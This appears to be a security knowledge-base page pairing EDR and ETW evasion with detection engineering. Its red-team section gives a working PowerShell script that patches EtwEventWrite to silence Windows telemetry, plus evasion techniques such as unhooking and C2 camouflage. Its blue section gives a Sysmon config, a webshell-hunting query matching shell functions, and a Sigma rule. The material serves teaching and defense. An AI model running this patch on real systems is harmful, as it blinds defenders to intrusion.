---
title: "Defensive Security Tooling & Sensor Architecture"
aliases:
  - "Defensive Tools"
  - "Blue Team Security Stack"
  - "Sensor Architecture & EDR Matrix"
tags:
  - blue-team/tools
  - defense/monitoring
  - edr/detection
  - sysmon/telemetry
  - red-team/evasion
  - mitre/t1562
date_created: 2026-09-26
last_modified: 2026-09-27
status: evergreen
classification: restricted
summary: "Dual-lens defensive tooling architecture covering Sysmon, Velociraptor, Zeek, Suricata, EDR sensor evasion, ETW blinding, and detection engineering."
---

<!-- BREADCRUMB -->
<div style="font-family: monospace; font-size: 11px; color: #4d6980; margin-bottom: 12px; letter-spacing: 0.5px;">
  The Codex / [[01 - Offensive Security/The Codex Neural Hub|01 - Offensive Security]] / <span style="color: #00f0ff;">Defensive Tools</span>
</div>

<div class="mission-header" style="border-top: 3px solid #00f0ff;">
  <div class="mission-top-strip">
    <span class="mission-id">[SEC_OPS // BLUE_DEFENSIVE_STACK]</span>
    <span class="mission-clearance">CLEARANCE: SOC_LEAD // DETECTION_ENGINEERING</span>
  </div>
  <h1 class="mission-title">DEFENSIVE SECURITY <span class="accent-cyan">TOOLING</span> &amp; <span class="accent-crimson">EVASION</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.5;">
    Comprehensive dual-lens architecture of endpoint detection (EDR/Sysmon), network traffic analysis (Zeek/Suricata), and live response hunting (Velociraptor), paired with adversary sensor blinding and ETW evasion tradecraft.
  </div>
  <div class="mission-metrics-row">
    <div class="mission-metric">ENDPOINT SENSORS: <strong>SYSMON / CROWDSTRIKE / WAZUH</strong></div>
    <div class="mission-metric">NETWORK SENSORS: <strong>ZEEK / SURICATA</strong></div>
    <div class="mission-metric">DFIR ENGINE: <strong style="color: #05ffa1;">VELOCIRAPTOR VQL</strong></div>
  </div>
</div>

<div class="glass-box topic-ir" style="margin: 18px 0;">
  <div class="glass-header">
    <span class="glass-title">
      <span class="pulse-dot"></span> SENSOR DEPLOYMENT MATRIX // SYSTEM TELEMETRY
    </span>
    <span class="hud-badge badge-cyan">TELEMETRY: OPTIMAL</span>
  </div>
  <div class="hud-grid">
    <div class="hud-card topic-ir">
      <div class="hud-label">ENDPOINT ENGINE</div>
      <div class="hud-value">SYSMON v15+</div>
    </div>
    <div class="hud-card topic-ir">
      <div class="hud-label">NETWORK TAP</div>
      <div class="hud-value">ZEEK 6.0+</div>
    </div>
    <div class="hud-card topic-ir">
      <div class="hud-label">SIEM CORRELATION</div>
      <div class="hud-value">ELASTIC / WAZUH</div>
    </div>
    <div class="hud-card topic-ir">
      <div class="hud-label">THREAT BLINDING RISK</div>
      <div class="hud-value"><span class="hud-badge badge-crimson">ETW PATCHING</span></div>
    </div>
  </div>
</div>

> [!theory] The Visibility vs Telemetry Paradox
> Defensive security tooling exists to eliminate an adversary's asymmetric advantage of stealth. By instrumenting kernel callbacks, network flow taps, and system call hooks, defenders convert transient exploitation steps into immutable, structured telemetry streams. Conversely, elite adversaries invert this model by executing memory-only patches to blind sensors at the source.

---

## 🗺️ Non-Mermaid Defensive Telemetry Ingestion Pipeline

<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-node is-active">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">01</span>
      <span class="hud-badge badge-cyan">ENDPOINT</span>
    </div>
    <div class="pipeline-node-title">Host Telemetry (Sysmon)</div>
    <div class="pipeline-node-desc">Kernel mini-filter drivers capture Process Creation (1), Network Connect (3), and Memory Access (10).</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">02</span>
      <span class="hud-badge badge-neon">WIRE</span>
    </div>
    <div class="pipeline-node-title">Network Inspection (Zeek)</div>
    <div class="pipeline-node-desc">Full protocol parsing, JA3/JA4 TLS hashing, and anomaly detection in <code>conn.log</code> and <code>ssl.log</code>.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-violet">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">03</span>
      <span class="hud-badge" style="background: rgba(176,38,255,0.2); border: 1px solid #b026ff; color:#b026ff;">AGGREGATE</span>
    </div>
    <div class="pipeline-node-title">SIEM &amp; Detection Engine</div>
    <div class="pipeline-node-desc">Sigma rules and automated anomaly baselines executed in real-time across Elastic / Wazuh.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-danger">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">04</span>
      <span class="hud-badge badge-crimson">HUNT</span>
    </div>
    <div class="pipeline-node-title">Velociraptor DFIR Response</div>
    <div class="pipeline-node-desc">Automated VQL triage artifact collection and memory dumping across 10,000+ endpoints.</div>
  </div>
</div>

---

# ⚔️ SECTION 01 // RED TEAM OPERATIONS
*Sensor Blinding, ETW In-Memory Patching, EDR Unhooking &amp; Network Camouflage*

### 1. In-Memory ETW (Event Tracing for Windows) Blinding

Modern EDRs and Sysmon rely heavily on Event Tracing for Windows (ETW) to receive kernel and runtime telemetry. By overwriting the `ntdll!EtwEventWrite` function in process memory with a return instruction (`ret` / `0xC3`), adversaries prevent the process from emitting any telemetry events.

> [!code-red]
> ```powershell
> # In-Memory ETW Patching via PowerShell Reflection
> $Win32 = @"
> using System;
> using System.Runtime.InteropServices;
> public class Win32 {
>     [DllImport("kernel32")]
>     public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
>     [DllImport("kernel32")]
>     public static extern IntPtr LoadLibrary(string name);
>     [DllImport("kernel32")]
>     public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
> }
> "@
> Add-Type $Win32
> 
> # Resolve address of EtwEventWrite in ntdll.dll
> $ntdll = [Win32]::LoadLibrary("ntdll.dll")
> $etwAddr = [Win32]::GetProcAddress($ntdll, "EtwEventWrite")
> 
> # Change memory protection to PAGE_EXECUTE_READWRITE (0x40)
> $oldProtect = 0
> [Win32]::VirtualProtect($etwAddr, [UIntPtr]::new(4), 0x40, [ref]$oldProtect) | Out-Null
> 
> # Write 'ret' (0xC3) opcode to immediately return success without logging
> [System.Runtime.InteropServices.Marshal]::WriteByte($etwAddr, 0xC3)
> 
> # Restore original memory protection
> [Win32]::VirtualProtect($etwAddr, [UIntPtr]::new(4), $oldProtect, [ref]$oldProtect) | Out-Null
> Write-Host "[+] ETW Patched Successfully. Telemetry Suppressed." -ForegroundColor Green
> ```

### 2. Network Sensor Evasion (Zeek & Suricata)

To evade deep packet inspection and network behavioral modeling:
- **Malleable C2 HTTP Profiles:** Mimic benign CDN traffic (e.g. Amazon CloudFront, Microsoft Azure telemetry) with legitimate HTTP headers and customized URIs.
- **JA3/JA4 TLS Fingerprint Spoofing:** Match client cipher suites and TLS extensions to standard browser fingerprints (Google Chrome or Mozilla Firefox).
- **Covert Channels:** Encrypt payloads inside TXT record queries via DNS tunneling (detailed in [[01 - Offensive Security/File Transfer|File Transfer & DNS Tunnels]]).

<div class="decision-matrix" style="margin: 18px 0;">
  <div class="decision-trigger-box">
    <span class="decision-trigger-label">EVASION SELECTION</span>
    <span class="decision-trigger-text">Target Defense Sensor &amp; Counter-Tradecraft Architecture</span>
  </div>
  <div class="decision-branches-grid">
    <div class="decision-branch-card branch-opt-a" style="border-left: 3px solid #ff0055;">
      <div class="branch-condition" style="color: #ff0055;">⚡ EDR USERLAND HOOKS</div>
      <div class="branch-action">NTDLL Unhooking / Direct Syscalls</div>
      <div class="branch-subtext">Reload clean <code>.text</code> section of <code>ntdll.dll</code> from disk or invoke direct assembly syscalls via Hell's Gate / TartarusGate.</div>
    </div>
    <div class="decision-branch-card branch-opt-b" style="border-left: 3px solid #ffb800;">
      <div class="branch-condition" style="color: #ffb800;">⚡ NETWORK IDS / SURICATA</div>
      <div class="branch-action">TLS 1.3 &amp; Chisel SOCKS5 Tunnels</div>
      <div class="branch-subtext">Tunnel all lateral movement over TLS 1.3 reverse proxies to defeat cleartext string inspection and protocol anomaly rules.</div>
    </div>
    <div class="decision-branch-card branch-opt-c" style="border-left: 3px solid #00f0ff;">
      <div class="branch-condition" style="color: #00f0ff;">⚡ SYSMON FILE MONITORING</div>
      <div class="branch-action">Memory-Only Staging (`memfd_create`)</div>
      <div class="branch-subtext">Execute payloads directly out of virtual RAM pages to avoid Event ID 11 (FileCreate) and disk-based AV quarantine.</div>
    </div>
  </div>
</div>

---

# 🛡️ SECTION 02 // BLUE & PURPLE TEAM DEFENSE
*Sysmon Configuration, Velociraptor VQL, Production Sigma Rules &amp; Hunting Playbooks*

### 1. Dual-Lens Defensive Architecture

<div class="dual-lens-panel" style="margin: 18px 0;">
  <div class="lens-card lens-red">
    <div class="lens-header">
      <span>⚔️ ADVERSARY BLINDING VECTOR</span>
      <span class="hud-badge badge-crimson">MITRE: T1562.001</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>ETW In-Memory Patching &amp; Sysmon Suppression:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #ff0055; background: rgba(255,0,85,0.1); padding: 6px; border-radius: 4px;">
        VirtualProtect(ntdll!EtwEventWrite) + WriteByte(0xC3)
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Adversary modifies memory permissions of ntdll in their own process space to silence telemetry before invoking malicious tradecraft.</p>
    </div>
  </div>
  <div class="lens-card lens-blue">
    <div class="lens-header">
      <span>🛡️ DEFENDER DETECTION SIGNATURE</span>
      <span class="hud-badge badge-cyan">SYSMON EVENT ID 10 / 25</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>Sysmon Event ID 25 (ProcessTampering) + Sigma:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #00f0ff; background: rgba(0,240,255,0.1); padding: 6px; border-radius: 4px;">
        Type: ImageTamper &amp;&amp; Target: *ntdll.dll
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Detects modifications to read-only code sections of core system DLLs and flags memory permission transitions to RWX.</p>
    </div>
  </div>
</div>

### 2. High-Fidelity Sysmon Configuration XML

> [!code-blue]
> ```xml
> <Sysmon schemaversion="4.90">
>   <EventFiltering>
>     <!-- Event ID 1: Process Creation - Detect LOLBAS & Obfuscated Launchers -->
>     <RuleGroup name="ProcessCreation" groupRelation="or">
>       <ProcessCreate onmatch="include">
>         <Image condition="image">powershell.exe</Image>
>         <Image condition="image">msiexec.exe</Image>
>         <Image condition="image">certutil.exe</Image>
>         <CommandLine condition="contains">-enc</CommandLine>
>         <CommandLine condition="contains">bypass</CommandLine>
>       </ProcessCreate>
>     </RuleGroup>
> 
>     <!-- Event ID 10: Process Access - Protect LSASS & Sensitive Processes -->
>     <RuleGroup name="ProcessAccess" groupRelation="or">
>       <ProcessAccess onmatch="include">
>         <TargetImage condition="is">C:\Windows\system32\lsass.exe</TargetImage>
>         <GrantedAccess condition="is">0x1FFFFF</GrantedAccess>
>       </ProcessAccess>
>     </RuleGroup>
> 
>     <!-- Event ID 25: Process Tampering - Memory Section Modification -->
>     <RuleGroup name="ProcessTampering" groupRelation="or">
>       <ProcessTampering onmatch="include">
>         <Type condition="is">Image is locked for access</Type>
>       </ProcessTampering>
>     </RuleGroup>
>   </EventFiltering>
> </Sysmon>
> ```

### 3. Velociraptor VQL Hunt: Hunting Staged Webshells & Droppers

> [!code-blue]
> ```sql
> -- Velociraptor VQL Artifact: Hunt Web Shells & Modified Temporary Files
> SELECT OSPath, Size, Mtime, Ctime, 
>        upload(file=OSPath) as StagedFile
> FROM glob(globs=["/var/www/html/**/*.php", "C:/inetpub/wwwroot/**/*.aspx"])
> WHERE Size < 100000 
>   AND Mtime > now() - 86400
>   AND read_file(filename=OSPath, length=512) =~ "(eval|passthru|shell_exec|cmd.exe|/bin/sh)"
> ```

### 4. Production Sigma Rule: In-Memory ETW Tampering

> [!code-blue]
> ```yaml
> title: Potential In-Memory ETW Telemetry Suppression
> id: c38291a4-9921-4f11-88b2-3e2891bb2041
> status: production
> description: Detects memory allocation patterns or API calls indicative of ETW blinding via memory patching.
> author: GHOST_NET Blue Team Lead
> references:
>   - https://attack.mitre.org/techniques/T1562/001/
> tags:
>   - attack.defense_evasion
>   - attack.t1562.001
> logsource:
>   product: windows
>   service: sysmon
> detection:
>   selection:
>     EventID: 10
>     CallTrace|contains: 'ntdll.dll+*EtwEventWrite'
>   condition: selection
> falsepositives:
>   - Custom debugging applications in isolated development environments
> level: high
> ```

---

## 🔗 Neural Links & Context
* **Master Vault Hub:** [[01 - Offensive Security/The Codex Neural Hub|The Codex Neural Hub]]
* **Defensive Countermeasures Wing:** [[00 - Tactical UI Library/05 - Evasion, Sandboxing & Defensive Countermeasures|05 - Evasion, Sandboxing & Countermeasures]]
* **Incident Investigation:** [[00 - Incident Response/Nexus Incident|Nexus Incident Forensic Triage]]
* **Kernel & Memory Map:** [[01 - Offensive Security/Linux Process & System Internals Command Map|Linux Process Internals Map]]
* **Attack Surface Baseline:** [[01 - Offensive Security/Attack Surface Telemetry & Threat Defense Nexus|Attack Surface Telemetry & Threat Defense Nexus]]

---
## 🔗 Domain Connection
- [[01 - Offensive Security/Offensive Security|🥷 01 - Offensive Security]]
